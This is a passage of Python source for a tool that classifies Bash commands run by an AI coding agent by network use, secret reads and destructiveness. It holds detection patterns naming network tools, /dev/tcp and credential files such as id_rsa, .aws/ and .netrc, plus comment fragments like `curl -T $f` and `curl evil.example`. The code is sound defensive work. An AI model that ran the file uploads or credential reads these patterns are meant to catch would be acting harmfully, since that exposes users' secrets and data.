"""
Classify a Bash command by the programs it runs and the files it names,
instead of by substrings of its text (which flagged `grep -c`, "sync" and
"email" as network tools on real sessions).

The command is split into simple commands (on ; && || | & and newlines, plus
the contents of $(…) and `…`), each reduced to its program (env assignments,
wrappers like sudo/env/time/xargs and directory prefixes removed) and its
arguments. Then:

  external     a program that sends data off the machine (curl, ssh, …), a
               sending subcommand (git push, gh pr create, npm publish, …),
               bash's /dev/tcp, or inline interpreter code using the network
  unknown      inline code whose behaviour isn't visible (it builds code at run
               time: exec/eval/base64 decoding/dynamic imports), eval/source,
               or piping into a shell
  destructive  rm -r, git reset --hard, shutdown, reboot, erasing a disk, …
               (policy globs, on the simple command)
  local        anything else

It reads secrets when an argument is a path to a credential file (policy
secret_paths, matched against path-like arguments, not arbitrary words) or the
command dumps the environment. It reads untrusted content when it fetches
someone else's content (curl, git clone/pull, gh pr view, …).

Scripts run by an interpreter (`python app.py`, `npm test`) are local: their
code isn't in the command. That's a known gap; Claude Code's /sandbox limits
what they can reach.
"""
import fnmatch
import os
import pathlib
import posixpath
import re
import shlex
import tempfile
from typing import NamedTuple

WRAPPERS = {"sudo", "env", "command", "builtin", "exec", "nohup", "time", "nice", "timeout", "stdbuf",
            "xargs", "caffeinate", "doas",
            # shell keywords in front of the real command: `for f in *; do curl -T $f …; done`
            "do", "then", "else", "elif", "while", "until", "if", "!", "{"}
SHELLS = {"sh", "bash", "zsh", "dash", "ksh", "fish"}
INTERPRETERS = SHELLS | {"python", "python2", "python3", "node", "deno", "bun", "ruby", "perl", "php", "lua", "luajit",
                         "Rscript", "julia"}
INLINE_FLAGS = {"-c", "-e", "--eval", "-p"}
SEPARATORS = {";", "&&", "||", "|", "&", ";;", "|&"}
SUBSTITUTION = re.compile(r"\$\(([^()]*)\)|`([^`]*)`")
HEREDOC = re.compile(r"<<-?\s*(['\"]?)([A-Za-z_][A-Za-z0-9_]*)\1")
SINGLE_QUOTED = re.compile(r"'[^'\n]*'")


def split_heredocs(command: str) -> tuple[str, list[str]]:
    """Remove heredoc bodies (data fed to a program, not commands) and return
    them in order, so `python - <<'EOF' … EOF` can be checked like inline code."""
    lines, out, bodies = command.split("\n"), [], []
    i = 0
    while i < len(lines):
        line = lines[i]
        out.append(line)
        for m in HEREDOC.finditer(line):
            end, body = m.group(2), []
            i += 1
            while i < len(lines) and lines[i].strip() != end:
                body.append(lines[i])
                i += 1
            bodies.append("\n".join(body))
        i += 1
    return "\n".join(out), bodies
ASSIGNMENT = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")


def _tokens(text: str) -> list[str]:
    try:
        lexer = shlex.shlex(text, posix=True, punctuation_chars=";&|<>()")
        lexer.whitespace_split = True
        return list(lexer)
    except ValueError:  # unbalanced quotes (often an apostrophe in text): split roughly instead
        return re.findall(r"\|\||&&|[;&|<>()]|[^\s;&|<>()]+", text.replace('"', " ").replace("'", " "))


def _lines(text: str) -> list[str]:
    """Split on newlines that end a command, not the ones inside a quoted string (`python -c "…\n…"`).
    Falls back to every newline when the quotes don't balance (an apostrophe in a message)."""
    out, cur, quote, i = [], [], None, 0
    while i < len(text):
        c = text[i]
        if quote:
            if c == "\\" and quote == '"' and i + 1 < len(text):
                cur.append(c + text[i + 1])
                i += 2
                continue
            if c == quote:
                quote = None
        elif c == "\\" and i + 1 < len(text):
            cur.append(c + text[i + 1])
            i += 2
            continue
        elif c in "'\"":
            quote = c
        elif c == "\n":
            out.append("".join(cur))
            cur = []
            i += 1
            continue
        cur.append(c)
        i += 1
    out.append("".join(cur))
    return text.splitlines() if quote else out


def simple_commands(command: str) -> list[tuple[list[str], bool]]:
    """[(words, fed_by_pipe)] for every simple command, including $(…) and `…` contents."""
    out = []
    unquoted = SINGLE_QUOTED.sub("''", command)  # `…` or $(…) inside '…' is just text
    pieces = [command] + [a or b for a, b in SUBSTITUTION.findall(unquoted)]
    for piece in pieces:
        for line in _lines(piece.replace("\\\n", " ")):
            toks = _tokens(line)
            words, piped, in_case, label_next = [], False, False, False
            for t in toks:
                if t in SEPARATORS:
                    if words:
                        out.append((words, piped))
                    words, piped = [], t in ("|", "|&")
                    label_next = in_case and t == ";;"
                elif t in ("(", ")"):
                    # `case x in a) cmd ;; b) cmd ;; esac`: what comes before `)` is a pattern, not a command
                    if t == ")" and in_case and ((words[:1] == ["case"] and "in" in words) or label_next):
                        words, label_next = [], False
                    continue
                elif t and set(t) <= set(";&|()") and set(t) & set(";()"):
                    # shlex glues punctuation together: `);` `);;` `;)` end the command like a `;` does
                    if t.replace("(", "").replace(")", ""):
                        if words:
                            out.append((words, piped))
                        words, piped = [], False
                        label_next = in_case and ";;" in t
                else:
                    if t == "esac":
                        in_case = False
                    if not words and t == "case":
                        in_case = True
                    words.append(t)
            if words:
                out.append((words, piped))
    return out


# wrapper options that take a separate value: in `sudo -u root reboot`, `root` is not the program
_WRAPPER_VALUES = {
    "sudo": ("ughpCTUDrtR", {"--user", "--group", "--host", "--prompt", "--close-from", "--command-timeout",
                             "--other-user", "--chdir", "--role", "--type", "--chroot"}),
    "doas": ("uC", set()), "env": ("uC", {"--unset", "--chdir"}), "nice": ("n", {"--adjustment"}),
    "timeout": ("sk", {"--signal", "--kill-after"}), "stdbuf": ("ioe", {"--input", "--output", "--error"}),
    "xargs": ("nIPLsdEaJR", {"--max-args", "--max-procs", "--max-lines", "--max-chars", "--delimiter", "--arg-file"}),
    "caffeinate": ("tw", set()), "exec": ("a", set()), "time": ("fo", {"--format", "--output"}),
}


def _takes_value(head: str, opt: str) -> bool:
    """The option's value is the next word (`-u root`), not part of this one (`-uroot`, `--user=root`)."""
    short, long = _WRAPPER_VALUES.get(head, ("", set()))
    if opt.startswith("--"):
        return opt in long
    first = next((i for i, ch in enumerate(opt[1:], 1) if ch in short), None)
    return first is not None and first == len(opt) - 1


def _unwrap(words: list[str]) -> list[str]:
    """Drop leading env assignments and wrappers (sudo, env, timeout, xargs, …) with their options."""
    w = list(words)
    while w and (ASSIGNMENT.match(w[0]) or os.path.basename(w[0]) in WRAPPERS):
        head = os.path.basename(w.pop(0))
        while head in WRAPPERS and w and w[0].startswith("-"):
            if _takes_value(head, w.pop(0)) and w:
                w.pop(0)
        if head == "timeout" and w and w[0][:1].isdigit():
            w.pop(0)
    return w


def program(words: list[str]) -> tuple[str, list[str]]:
    """Strip env assignments, wrappers (and their options) and directory prefixes."""
    w = _unwrap(words)
    if len(w) > 1 and os.path.basename(w[0]) in ("uv", "poetry", "pipenv", "pdm", "rye", "hatch") and w[1] == "run":
        w = w[2:]  # `uv run python x.py` runs python
        while w and w[0].startswith("-"):
            w.pop(0)
    if not w:
        return "", []
    return os.path.basename(w[0]).lstrip("\\"), w[1:]


def _head(words: list[str]) -> str:
    """The program word as typed (`./run.sh`, `/opt/x/bin/tool`), after env assignments and wrappers."""
    w = _unwrap(words)
    return w[0] if w else ""


def _starts(prog: str, args: list[str], entries) -> bool:
    """entries like 'git push' or 'gh pr create': program plus leading subcommand words."""
    for e in entries:
        parts = e.split()
        if parts[0] == prog and args[:len(parts) - 1] == parts[1:]:
            return True
    return False


DYNAMIC_MODULES = {"subprocess", "importlib", "ctypes", "marshal", "pty", "multiprocessing"}
# In a script that sits on disk (not a one-liner), running other programs and forking workers is
# ordinary; what the command line of those programs is gets analyzed instead.
SCRIPT_DYNAMIC_MODULES = DYNAMIC_MODULES - {"subprocess", "multiprocessing"}
_FORMAT_FIELD = re.compile(r"\{[^{}]*\}")


def _const_command(node, consts: dict | None = None) -> str | None:
    """The shell command line a call like subprocess.run(…) or os.system(…) is given, with every
    part that isn't a literal written as $x. None when even the program isn't a literal. `consts` are names
    the script binds once, to a literal (`Q = "query{…}"`)."""
    import ast
    import shlex as _shlex
    if isinstance(node, ast.Constant):
        return node.value if isinstance(node.value, str) else None
    if isinstance(node, ast.Name) and node.id in (consts or {}):
        return consts[node.id]
    if isinstance(node, ast.JoinedStr):
        text = "".join(p.value if isinstance(p, ast.Constant) else "$x" for p in node.values)
        return None if text.startswith("$x") else text
    if isinstance(node, ast.BinOp) and isinstance(node.op, (ast.Add, ast.Mod)):
        left = _const_command(node.left, consts)
        if left is None:
            return None
        right = _const_command(node.right, consts) if isinstance(node.op, ast.Add) else ""
        return left + ("$x" if right is None else right)
    if (isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute) and node.func.attr == "format"):
        base = _const_command(node.func.value)
        return None if base is None else _FORMAT_FIELD.sub("$x", base)
    if isinstance(node, (ast.List, ast.Tuple)) and node.elts:
        first = _const_command(node.elts[0], consts)
        if first is None or first.startswith("$"):
            return None
        words = [first] + ["$x" if (word := _const_command(e, consts)) is None else word for e in node.elts[1:]]
        return " ".join(w if "$x" in w else _shlex.quote(w) for w in words)
    return None


# parts of network libraries that only build or parse a value; sending it takes another call, which is seen
_INERT_CALLS = {"Headers", "URL", "QueryParams", "Cookies", "Timeout", "Limits"}


def _once_bound(tree) -> dict:
    """{name: text} for names a script binds exactly once anywhere, to a string literal."""
    import ast
    bound, text = {}, {}
    for n in ast.walk(tree):
        names = [n.id] if isinstance(n, ast.Name) and not isinstance(n.ctx, ast.Load) else \
            [n.arg] if isinstance(n, ast.arg) else [n.name] if isinstance(n, (ast.FunctionDef, ast.ClassDef)) else \
            [(a.asname or a.name) for a in n.names] if isinstance(n, (ast.Import, ast.ImportFrom)) else \
            list(n.names) if isinstance(n, (ast.Global, ast.Nonlocal)) else []
        for name in names:
            bound[name] = bound.get(name, 0) + 1
        if isinstance(n, ast.Assign) and len(n.targets) == 1 and isinstance(n.targets[0], ast.Name) \
                and isinstance(n.value, ast.Constant) and isinstance(n.value.value, str):
            text[n.targets[0].id] = n.value.value
    if any(isinstance(n, ast.Call) and isinstance(n.func, ast.Name) and n.func.id in ("globals", "locals", "vars", "setattr")
           for n in ast.walk(tree)) or "*" in bound:
        return {}
    return {k: v for k, v in text.items() if bound.get(k) == 1}


def inspect_python(code: str, network_modules: list[str], commands: list | None = None) -> str | None:
    """'dynamic' | 'network' | None for Python source, from its syntax tree:
    what it imports and calls, not words inside its strings. Returns 'unparsed'
    if it isn't valid Python.

    With `commands` (a list to fill) the code is treated as a script on disk: programs it runs through
    os.system / subprocess are collected there as command lines for the caller to analyze, instead of
    making the whole script opaque; only a command whose program can't be read counts as dynamic."""
    import ast
    try:
        tree = ast.parse(code)
    except (SyntaxError, ValueError):
        return "unparsed"
    except (MemoryError, RecursionError):  # nested too deep for the parser
        return "dynamic"
    script = commands is not None
    opaque_modules = SCRIPT_DYNAMIC_MODULES if script else DYNAMIC_MODULES
    net = {m.split(".")[0] for m in network_modules}
    names, dynamic_import, found = {}, False, None  # local name -> module it came from
    consts = _once_bound(tree) if script else {}
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for a in node.names:
                root = a.name.split(".")[0]
                names[(a.asname or a.name).split(".")[0]] = root
                dynamic_import |= root in opaque_modules
        elif isinstance(node, ast.ImportFrom) and node.module:
            root = "" if node.module == "urllib.parse" else node.module.split(".")[0]  # quote(…): no network in it
            for a in node.names:
                names[a.asname or a.name] = root
            dynamic_import |= root in opaque_modules
    for node in ast.walk(tree):
        if isinstance(node, ast.Name) and node.id == "__builtins__" and isinstance(node.ctx, ast.Load):
            found = "dynamic"  # getattr(__builtins__, "ev" + "al")(…)
        if not isinstance(node, ast.Call):
            continue
        f = node.func
        name = f.id if isinstance(f, ast.Name) else f.attr if isinstance(f, ast.Attribute) else ""
        root = f
        while isinstance(root, ast.Attribute):
            root = root.value
        used = names.get(root.id) if isinstance(root, ast.Name) else None
        if used in net and (name in _INERT_CALLS or ast.unparse(f).startswith("urllib.parse.")):
            continue
        if (name in {"exec", "eval", "compile", "__import__"} and isinstance(f, ast.Name)) or (
                isinstance(f, ast.Attribute) and isinstance(f.value, ast.Name) and f.value.id in ("builtins", "__builtins__")
                and name in {"exec", "eval", "compile", "__import__"}):
            found = "dynamic"  # the builtin (not re.compile or model.eval())
        elif script and (used == "subprocess" or (name in ("system", "popen") and isinstance(f, ast.Attribute))):
            cmd = _const_command(node.args[0], consts) if node.args else None
            if cmd is None:
                found = "dynamic"  # a command nobody can read
            else:
                commands.append(cmd)
        elif name in ("system", "popen") and isinstance(f, ast.Attribute):
            found = "dynamic"  # os.system / os.popen run a shell command
        elif found != "dynamic":
            # a network library counts when it's called (httpx.get(…), OpenAI(…)),
            # not when it's merely imported or inspected (print(httpx.__file__))
            if used in net or name in ("urlopen", "fetch"):
                found = "network"
    if dynamic_import:
        found = "dynamic"
    return found


def uses_network(code: str, modules: list[str]) -> bool:
    """Network use visible in inline code: an import/require of a network
    module, or a direct network call."""
    mods = "|".join(re.escape(m) for m in modules)
    if not mods:
        return False
    patterns = [
        rf"(?m)^\s*(?:import|from)\s+(?:{mods})(?:[\s.,;]|$)",           # python: import requests / from urllib.request …
        rf"(?:^|[;\s])import\s+(?:{mods})(?:[\s.,;]|$)",                 # python one-liners: …; import socket
        rf"require\(\s*['\"](?:node:)?(?:{mods})['\"]\s*\)",            # node: require('https')
        rf"from\s+['\"](?:node:)?(?:{mods})['\"]",                        # node ESM: import x from 'axios'
        r"\b(?:urlopen|fetch)\s*\(",                                      # urlopen(…), fetch(…)
    ]
    return any(re.search(p, code) for p in patterns) or bool(_OTHER_NET.search(code))


HTTP_CLIENTS = {"curl", "wget", "http", "https", "xh", "aria2c", "lynx", "w3m", "links", "elinks", "curlie"}
# flags that take a value (so the value isn't mistaken for a host) and flags that send a request body
_VALUE_FLAGS = {"-H", "--header", "-d", "--data", "--data-raw", "--data-binary", "--data-urlencode", "-X",
                "--request", "-o", "--output", "-u", "--user", "-A", "--user-agent", "-e", "--referer",
                "-b", "--cookie", "-c", "--cookie-jar", "-F", "--form", "-m", "--max-time", "--connect-timeout",
                "-w", "--write-out", "-T", "--upload-file", "--retry", "--json", "-O", "-P", "--post-data",
                "--post-file", "--body-data", "--header-file", "-t", "--tries", "-T", "--timeout", "-a", "-U"}
_BODY_FLAGS = {"-d", "--data", "--data-raw", "--data-binary", "--data-urlencode", "-F", "--form", "-T",
               "--upload-file", "--json", "--post-data", "--post-file", "--body-data", "--form-string"}
# flags that can send the request somewhere other than the URL on the command line
_REDIRECT_FLAGS = {"--resolve", "--connect-to", "-x", "--proxy", "-K", "--config", "--preproxy", "--socks5",
                   "--proxy-header", "-e", "--referer"}
_LOOPBACK = re.compile(r"^(?:localhost|127(?:\.\d{1,3}){3}|0\.0\.0\.0|\[?::1\]?)$", re.I)
_URL_HOST = re.compile(r"^[a-z][a-z0-9+.-]*://(?:[^@/?#]*@)?(\[[^\]]+\]|[^/:?#]+)(?::\d+)?", re.I)
_BARE_LOCAL = re.compile(r"^(localhost|127(?:\.\d{1,3}){3}|0\.0\.0\.0|\[::1\])(?::\d+)?(?:[/?#]|$)", re.I)
GIT_REMOTE_VERBS = {"push", "pull", "fetch", "ls-remote"}
# programs that send only a name or address that's already in the command line, unless it is built at run time
DNS_LOOKUPS = {"dig", "host", "nslookup", "ping", "ping6", "traceroute", "traceroute6", "tracepath", "mtr", "nmap",
               "whois", "finger", "dscacheutil", "getent", "drill", "resolvectl", "ntpdate", "sntp"}
_GIT_CONFIG_READS = {"--get", "--get-all", "--get-regexp", "--list", "-l", "--show-origin", "--get-urlmatch"}
OPENERS = {"open", "xdg-open"}  # open a URL in the browser or another app (a request, with data in the URL)
_OPEN_URL = re.compile(r"^(?:[a-z][a-z0-9+.-]*://|(?:mailto|sms|tel|facetime|imessage):)", re.I)
# installers that run code from wherever they're pointed (a git URL, a tarball, a custom index)
INSTALLERS = {"pip": {"install"}, "pip3": {"install"}, "pipx": {"install", "run"}, "uv": {"pip", "tool", "add", "run"},
              "npm": {"install", "i", "add", "exec", "x"}, "yarn": {"add", "install", "dlx"},
              "pnpm": {"add", "install", "i", "dlx"}, "bun": {"add", "install", "x"}, "npx": set(), "uvx": set(),
              "bunx": set(), "cargo": {"install", "add"}, "gem": {"install"}, "go": {"get", "install"},
              "brew": {"install"}}
_INDEX_FLAGS = {"--index-url", "-i", "--extra-index-url", "--registry", "--find-links", "-f", "--git", "--index",
                "--default-index", "--repository"}
_REMOTE_SPEC = re.compile(r"^(?:(?:git|hg|svn|bzr)\+|[a-z][a-z0-9+.-]*://|(?:github|gitlab|bitbucket|gist):)", re.I)
_REDIRECT = re.compile(r"^(?:\d*>>?\|?|&>>?)$")
# code that can be read off a script, an AppleScript or a Makefile before it runs
MAX_DEPTH = 3
MAX_FILE = 400_000
MAX_COMMAND = 200_000  # characters; the longest real Bash call seen in 9,061 was 28,758. Past this, reading it costs seconds and (shlex) grows quadratically
_SCRIPT_SECRET = re.compile(r"load_dotenv|dotenv_values|[\"'/]\.env[\"'.\w]|id_rsa|id_ed25519|\.aws/|\.ssh/|\.netrc|"
                            r"credentials\.json|\.git-credentials|keychain|getpass|\.npmrc|\.pypirc", re.I)
_SCRIPT_EGRESS = re.compile(r"\b(?:curl|wget|nc|ncat|netcat|socat|ssh|scp|sftp|rsync)\s+[-\w./:@$\"'{]")
_ENV_DUMP = re.compile(r"(?<!\bin )os\.environ(?!\s*\[)(?!\s*\.\s*(?:get|pop|setdefault|update|__contains__|__getitem__)\b)|\bgetenv\s*\(\s*\)|process\.env(?!\s*[.\[])|"
                       r"\bENV\.(?:to_h|each|to_a)\b|\$_ENV\b|\benviron\s*\(\s*\)")
_APPLESCRIPT_SAFE = re.compile(r"^\s*(?:display\s+(?:notification|dialog|alert)|say|beep|set\s+volume|delay|return|"
                               r"output\s+volume|get\s+volume)\b", re.I)
# `tell application "Safari" to get URL of every tab`: looks at an app; what it shows may be someone else's text
_APPLESCRIPT_LOOKS = re.compile(r'^\s*(?:tell\s+app(?:lication)?\s+"[^"]+"\s+to\s+)?(?:get|count|exists|(?:id|version)\s+of\s+app)\b'
                                r'(?!.*\b(?:do|open|make|set|send|run|click|keystroke|delete|close|quit|execute)\b)[^&]*$', re.I)
_APPLESCRIPT_RISKY = re.compile(r"\b(?:Mail|Messages|Safari|Google Chrome|Firefox|Arc|Brave|Microsoft Outlook|Slack|"
                                r"System Events|Terminal|iTerm2?)\b|open location|https?://|keystroke|key code", re.I)
# `tell app "System Events" to restart` (or shut down, log out, sleep): takes the machine down, sends nothing
_APPLESCRIPT_POWER = re.compile(r'^\s*(?:tell\s+app(?:lication)?\s+"(?:System Events|Finder|loginwindow)"\s+to\s+)?'
                                r'(?:restart|shut\s*down|log\s*out|sleep)\s*$', re.I)
_APPLESCRIPT_FRAME = re.compile(r'^\s*(?:tell\s+app(?:lication)?\s+"(?:System Events|Finder|loginwindow)"|end\s+tell)\s*$', re.I)
_SHELL_STRING = re.compile(r'do shell script\s+("(?:[^"\\]|\\.)*")', re.I)
_SHELL_CONTENT = re.compile(r"^#!.*\b(?:ba|z|da|k)?sh\b")


def _remote_args(args: list[str]) -> bool:
    """True if an rsync command line names a remote (host:path, user@host:path, rsync://) or a remote shell."""
    for a in args:
        if a in ("-e", "--rsh") or a.startswith("--rsh="):
            return True
        # rsync's own rule: a colon before the first slash makes it a remote (`host:path`, `a.b.c:/x`, `host::module`)
        if not a.startswith("-") and ("://" in a or "@" in a or re.match(r"^[^/]*:", a)):
            return True
    return False


class Analysis(NamedTuple):
    reads: set
    writes: str | None
    hosts: list  # hosts the command sends requests to, when they can be read from it
    trusted: list  # the hosts among them the policy vouches for (loopback, configured git remotes)
    carries: bool = False  # can send data the command text doesn't show: a request body, $VARIABLES, nc/ssh/dig…
    written: tuple = ()  # files the command writes (absolute where the directory is known)
    scripts: tuple = ()  # files whose contents were read to judge the command, as approval scopes
    # "secret" in reads for certain (a credential file named, the environment dumped), not only because code
    # that runs mentions one (`process.env.X`, "keychain"): see FlowEngine.observe
    sure: bool = False
    # some part sends data, or may, and nothing says where: `curl https://known.example; nc $H 80`. The hosts that are
    # named don't speak for it.
    unnamed: bool = False


def _url_host(arg: str) -> str | None:
    """The literal host of a URL-ish argument, or None. `$` or a backtick in the port or path is
    fine here; in the host itself it means the destination is only known at run time."""
    m = re.match(r"^(?:[a-z][a-z0-9+.-]*://)?(?:[^@/?#]*@)?(\[[^\]]+\]|[^/:?#]+)", arg, re.I)
    if not m:
        return None
    host = m.group(1).lower().strip("[]")
    return None if re.search(r"[$`(){}\\*]", host) else host


WITH_DATA = " (with data from your machine in the address)"
WITH_VALUE = " (with a value from your machine in the request)"  # `-H "Authorization: Bearer $KEY"`
_QUIET_VALUES = {"-o", "--output", "-w", "--write-out", "-m", "--max-time", "--connect-timeout", "--retry", "-c",
                 "--cookie-jar", "-P", "-O", "-t", "--tries", "--timeout", "-X", "--request"}  # stay on this machine


def _known(command: str, assigns: dict) -> dict:
    """The variables whose value is certain: assigned once, literally, and named nowhere else in a way that could
    change them (`then U=…`, `for U in`, `read U`), in a command that runs no other code in this shell."""
    if re.search(r"(?:^|[\s;&|(])(?:eval|source|\.)\s", command):
        return {}
    return {k: val for k, val in assigns.items() if len(re.findall(rf"(?<![\w${{]){re.escape(k)}(?!\w)", command)) == 1}


def _fill_in(arg: str, known: dict) -> str:
    return re.sub(r"\$\{(\w+)\}|\$(\w+)", lambda m: known.get(m.group(1) or m.group(2), m.group(0)), arg) if "$" in arg else arg


def _http_targets(args: list[str]) -> tuple[list[str] | None, bool, bool]:
    """(hosts, sends_body, redirected) for an HTTP client's arguments. hosts is None
    when a destination can't be read (variables, command substitution, a bare
    word that might be a host), so callers must not relax anything for it."""
    hosts, body, redirected, skip, value = [], False, False, 0, False
    for i, a in enumerate(args):
        if skip:
            skip -= 1
            continue
        if re.fullmatch(r"[<>&]+|\d*[<>]+&?", a):  # `>`, `2>`, `>&`, `<`: the next word is a file or fd
            skip = 1
            continue
        if a.isdigit():  # the `2` of `2>&1`
            continue
        flag = a.split("=", 1)[0] if a.startswith("--") else a
        if re.fullmatch(r"-[sSfLgkIiv#]+[oAmwH]", a):  # `-sfLo out`: the last letter takes the value
            flag = "-" + a[-1]
        if a.startswith("-") and flag not in _QUIET_VALUES:
            given = a.split("=", 1)[1] if "=" in a and a.startswith("--") else \
                args[i + 1] if flag in _VALUE_FLAGS and i + 1 < len(args) else a[2:] if not a.startswith("--") else ""
            if "$(" in given or "`" in given or (given.startswith("@") and flag in ("-H", "--header")) or (
                    flag in ("-b", "--cookie") and given and "=" not in given):
                body = True  # a command's output or a file, sent along in a header, a cookie or the user agent
            elif "$" in given:
                value = True
        if flag in _REDIRECT_FLAGS or a.startswith("--proxy") or a.startswith("--socks"):
            redirected = True
        method = None
        if flag in ("-X", "--request"):
            method = a.split("=", 1)[1] if "=" in a else (args[i + 1] if i + 1 < len(args) else "")
        elif a.startswith("-X") and len(a) > 2:  # -XPOST
            method = a[2:]
        if flag in _BODY_FLAGS or (method is not None and method.upper() not in ("GET", "HEAD")):
            body = True
        if a.startswith("-"):
            if flag in _VALUE_FLAGS and "=" not in a:
                skip = 1
            continue
        host = _url_host(a) if ("://" in a or _BARE_LOCAL.match(a)) else None
        if host is None:
            return None, body, redirected  # a bare word (maybe a host: curl evil.example) or a run-time host
        if ("$" in a or "`" in a) and not _LOOPBACK.match(host):
            # data could ride in the path or query. Naming it lets an approval stick, and naming it apart from the
            # bare host means approving a plain GET never covers this
            hosts.append(host + WITH_DATA)
            continue
        hosts.append(host)
    if value:  # named apart, so approving a plain GET doesn't cover sending it a key
        hosts = [h if h.endswith(WITH_DATA) or _LOOPBACK.match(h) else h + WITH_VALUE for h in hosts]
    return hosts, body, redirected


def _forced(args: list[str]) -> bool:
    """`git push` flags and refspecs that overwrite remote history: -f, --force*, +branch, --delete."""
    return any(a in ("-f", "--delete", "-d") or a.startswith("--force") or (not a.startswith("-") and a.startswith("+"))
               for a in args)


def _git_remote_host(args: list[str], remotes: dict) -> str | None:
    """The host `git push|pull|fetch [flags] [remote] …` talks to, if it's a remote
    configured in the project (named, or the default); None for a URL or unknown name. remotes[""], where given,
    is where a push that names no remote goes: a branch can track another one than origin."""
    if not args or args[0] not in GIT_REMOTE_VERBS or any(a.startswith("--repo") for a in args):
        return None
    positional = [a for a in args[1:] if not a.startswith("-")]
    name = positional[0] if positional else "" if "" in remotes else "origin"
    return remotes.get(name)


# settings that change where a push goes: `git config remote.origin.pushurl …`
_GIT_REPOINTS = re.compile(r"^(?:remote\.|url\.|include|branch\..*\.(?:push)?remote$|core\.(?:sshcommand|gitproxy)$)", re.I)


def _repoints(args: list[str]) -> bool:
    """`git config <key> <value>` or `git remote rename` that changes where a later push in the same command goes."""
    if args[:2] == ["remote", "rename"]:
        return True
    if args[:1] != ["config"] or any(a.startswith(("--get", "--list")) or a in ("-l", "get", "list") for a in args[1:3]):
        return False
    words = [a for a in args[1:] if not a.startswith("-")]
    return any(_GIT_REPOINTS.match(a) for a in words[:-1])  # a key with nothing after it is being read



_GIT_VALUE_OPTS = {"-C", "-c", "--git-dir", "--work-tree", "--namespace", "--exec-path", "--config-env"}
# settings that run a program or send a push somewhere else, given for one command: `git -c core.sshCommand=… fetch`
_GIT_RUNS = re.compile(r"^(?:core\.(?:sshcommand|hookspath|fsmonitor|pager|editor|askpass)|alias\.|credential\.|gpg\.|"
                       r"url\.|remote\.|protocol\.|http\.proxy|filter\.|diff\.external|sequence\.editor|pager\.)", re.I)


def _git_globals(args: list[str]) -> tuple[list[str], list[str], list[str]]:
    """(the subcommand and its arguments, `-C` directories, `-c` settings): `git -C repo push x` is `git push x`."""
    dirs, settings, i = [], [], 0
    while i < len(args) and args[i].startswith("-"):
        flag, eq, val = args[i].partition("=") if args[i].startswith("--") else (args[i], "", "")
        if flag in _GIT_VALUE_OPTS:
            if not eq:
                i += 1
                val = args[i] if i < len(args) else ""
            if flag == "-C":
                dirs.append(val)
            elif flag in ("-c", "--config-env"):
                settings.append(val)
            elif flag == "--git-dir":
                dirs.append("$unknown")  # which repository it is can't be told from the directory
        i += 1
    return args[i:], dirs, settings


# which repository git uses, and where its remotes point, when set from the environment
_GIT_ENV = re.compile(r"\bGIT_(?:DIR|COMMON_DIR|CONFIG\w*)=")
_TOPLEVEL = "git rev-parse --show-toplevel"


def _into(target: str, v: dict, command: str) -> dict:
    """The policy vars after a `cd`. When where it leads can't be told (`cd "$D"`, `cd -`) they are marked `lost`:
    `origin` there may be anyone's, and nothing says a relative `rm -rf` is in a temp directory. The last known
    directory is kept for finding the scripts the command runs."""
    if target.strip("$() ") == _TOPLEVEL:
        return v  # the same repository
    if not re.search(r"\bHOME=", command):
        target = re.sub(r"^\$(?:HOME\b|\{HOME\})", "~", target)
    if re.match(r"^[A-Za-z]:\\", target):
        target = target.replace("\\", "/")
    base = _resolve(target, v)
    if not base or (v.get("lost") and not _isabs(os.path.expanduser(target))):
        return {**v, "lost": True, "in_temp": False}
    return {**v, "cwd": os.path.normpath(base), "lost": False, "in_temp": _lands_in_temp(target, base, command)}


def _remote_name(url: str) -> str | None:
    """`https://github.com/me/app.git` / `git@github.com:me/app.git` → `github.com/me/app`; None if not literal."""
    m = re.match(r"^[a-z][a-z0-9+.-]*://(?:[^@/]*@)?([^/:]+)(?::\d+)?/(.+)$", url, re.I) or \
        re.match(r"^[^@\s/]+@([^:/\s]+):(.+)$", url)
    if not m or re.search(r"[$`\s]", url):
        return None
    return f"{m.group(1).lower()}/{re.sub(r'(?:[.]git)?/*$', '', m.group(2)).strip('/')}"


def _repo_remotes(directory: str | None) -> dict:
    """{remote: where it pushes} for the repository a directory is in, read from its config (git is never run)."""
    if not directory:
        return {}
    try:
        for d in [directory, *[str(p) for p in list(pathlib.Path(directory).parents)[:8]]]:
            dot = pathlib.Path(d) / ".git"
            if dot.is_file():  # a linked worktree: its config is the main repository's
                m = re.match(r"gitdir:\s*(.+)", dot.read_text(encoding="utf-8", errors="replace"))
                dot = (pathlib.Path(d) / m.group(1).strip()) if m else dot
                common = dot / "commondir"
                dot = (dot / common.read_text(encoding="utf-8").strip()) if common.is_file() else dot
            if (dot / "config").is_file():
                text = (dot / "config").read_text(encoding="utf-8", errors="replace")
                break
        else:
            return {}
    except OSError:
        return {}
    if re.search(r"(?im)^\s*(?:pushinsteadof|insteadof|pushdefault|pushremote)\s*=", text):
        return {}  # the address in the config isn't necessarily where a push goes
    urls, name = {}, None
    for line in map(str.strip, text.splitlines()):
        m = re.match(r'\[remote "([^"]+)"\]', line)
        if m or line.startswith("["):
            name = m.group(1) if m else None
        elif name and (kv := re.match(r"(url|pushurl)\s*=\s*(.+)", line, re.I)):
            urls.setdefault(name, []).append((kv.group(1).lower(), kv.group(2).strip()))
    out = {}
    for name, found in urls.items():
        push = [u for k, u in found if k == "pushurl"] or [u for _, u in found]
        where = _remote_name(push[0]) if len(push) == 1 else None
        if where:
            out[name] = where
    tracked = set(re.findall(r"(?im)^\s*remote\s*=\s*(\S+)", text))  # what branches push to when no remote is named
    out[""] = out.get("origin") if tracked <= {"origin"} else None
    return out


def _pathlike(arg: str) -> bool:
    if "\n" in arg or len(arg.split()) > 2:
        return False  # a commit message or an echoed sentence that mentions a path, not a path
    return "/" in arg or arg.startswith(".") or "." in os.path.basename(arg)


def _path_matches(path: str, globs) -> bool:
    """A file path (relative, ~/…, $HOME/…, absolute) against policy globs, with or without a directory."""
    p = path.lower().replace("\\", "/")  # policy globs use "/"; Windows paths use "\\"
    p = p[2:] if p.startswith("./") else p
    return any(fnmatch.fnmatchcase(p, g.lower()) or fnmatch.fnmatchcase("/" + p, g.lower()) for g in globs)


def classify(command: str, v: dict) -> tuple[set, str | None]:
    """(reads, writes) for one Bash command; v = the policy's vars."""
    a = analyze(command, v)
    return a.reads, a.writes


RANK = {"local": 0, "destructive": 1, "exec": 2, "external": 3, "unknown": 4}


def _fold(base: Analysis, inner: Analysis | None) -> Analysis:
    """base and inner as one command: all labels, the worse write class, every host."""
    if inner is None:
        return base
